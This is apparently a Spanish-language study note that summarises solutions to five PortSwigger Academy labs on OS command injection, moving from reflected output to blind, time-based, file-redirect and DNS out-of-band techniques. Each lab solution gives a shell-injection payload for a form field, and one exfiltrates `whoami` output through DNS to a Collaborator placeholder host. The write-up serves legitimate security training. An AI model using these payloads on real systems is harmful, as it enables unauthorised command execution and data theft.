---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/os-command-injection"
formato: curso
leido: 
aliases:
  - PortSwigger command injection
tags:
  - dominio/web
---

# @portswigger-command-injection-labs

## De qué va

Academy de PortSwigger, módulo **OS command injection**. Cinco labs que recorren el eje de retroalimentación de [[MOC - Command injection]]: de salida directa a ciego por tiempo, por redirección a archivo y fuera de banda.

Criterio en el MOC; separadores y comandos por SO en [[Command injection - matriz de referencia]].

## Progresión del módulo

Salida visible → ciego por retardo → ciego con salida redirigida a archivo servido → ciego fuera de banda (DNS) → exfil fuera de banda.

## Labs

### OS command injection, simple case

> [!example]- Solución
> **Aísla:** salida reflejada → [[MOC - Command injection]]
> El chequeo de stock concatena `storeID`/`productID` en un comando shell. Inyectar `& whoami &` en uno de los parámetros → la salida del comando aparece en la respuesta.

^simple

### Blind OS command injection with time delays

> [!example]- Solución
> **Aísla:** ciego por tiempo
> Formulario de feedback sin salida visible. `& ping -c 10 127.0.0.1 &` en el campo email → la respuesta tarda ~10 s, confirma ejecución.

^ciego-tiempo

### Blind OS command injection with output redirection

> [!example]- Solución
> **Aísla:** ciego con salida a archivo
> `& whoami > /var/www/images/output.txt &`. Luego cargar la imagen con `?filename=output.txt` → se sirve el contenido del comando.

^redireccion-archivo

### Blind OS command injection with out-of-band interaction

> [!example]- Solución
> **Aísla:** ciego fuera de banda
> `& nslookup BURP-COLLAB &` → hit DNS en Collaborator confirma ejecución.

^oob-interaccion

### Blind OS command injection with out-of-band data exfiltration

> [!example]- Solución
> **Aísla:** exfil fuera de banda
> `& nslookup \`whoami\`.BURP-COLLAB &` → el usuario sale como subdominio en el log DNS. (Backticks o `$(whoami)`.)

^oob-exfil

## Qué me llevo

- [ ] Validar en lab → variantes de [[MOC - Command injection]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Separadores y comandos por SO → [[Command injection - matriz de referencia]]

## Notas

Los cinco labs son la base; inyección de argumentos (sin metacaracteres de shell) es otro eje → [[Argument injection - abuso de flags]], que no tiene lab acá.
